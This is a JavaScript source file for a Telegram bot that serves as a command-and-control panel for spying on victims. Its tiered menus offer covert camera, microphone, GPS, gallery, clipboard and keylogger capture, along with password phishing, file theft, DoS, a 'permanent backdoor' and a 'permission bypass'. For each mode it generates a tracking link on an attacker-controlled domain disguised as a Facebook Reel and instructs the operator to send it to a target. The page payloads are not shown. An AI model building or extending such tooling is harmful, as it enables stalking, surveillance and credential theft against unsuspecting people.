const { Telegraf, Markup } = require('telegraf');

const bot = new Telegraf(process.env.BOT_TOKEN);
const DOMAIN = `https://myc2bot.vercel.app`;

// --- LAYER 1: NORMAL ---
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('📍 GPS Loc', 'link_loc_gps'), Markup.button.callback('🌐 IP Loc', 'link_loc_ip')],
  [Markup.button.callback('🎤 Mic 10s', 'link_mic_10'), Markup.button.callback('📁 Gallery', 'link_gallery')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);

// --- LAYER 2: MIDDLE ---
const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('🎥 Front Video', 'link_vid_front'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('📋 Clipboard Grab', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);

// --- LAYER 3: EXTREME ---
const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️‍♂️ Phish Password', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 Max Volume', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);

// --- LAYER 4: SUPER HIGH ---
const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️‍♂️ SE Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notification', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Full Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);

// --- LAYER 5: KING ---
const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam (Zero Click)', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super')]
]);

bot.start((ctx) => {
  ctx.reply('🎯 *Master C2 Panel (Normal)*\nSelect:', { parse_mode: 'Markdown', ...menuNormal });
});

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  
  if (action === 'menu_normal') return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal });
  if (action === 'menu_middle') return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle });
  if (action === 'menu_extreme') return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme });
  if (action === 'menu_super') return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper });
  if (action === 'menu_king') return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing });

  const token = 't_' + Math.random().toString(36).substring(2, 7);
  let mode = action.replace('link_', '');
  
  // MASKING LOGIC (Fake Facebook Reel URL)
  const fakeReelID = Math.floor(Math.random() * 90000000) + 10000000;
  let link = `${DOMAIN}/reel/${fakeReelID}?t=${token}&mode=${mode}`;

  ctx.reply(`🔗 *Fake Reel Link generated:*\n\n\`${link}\`\n\n_Send this URL to target. It looks like a real FB Reel._`, { parse_mode: 'Markdown' });
  ctx.answerCbQuery('Generated!');
});

module.exports = async (req, res) => {
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); } 
    catch (e) { res.status(500).send('Error'); }
  } else { res.status(200).send('Bot Running'); }
};
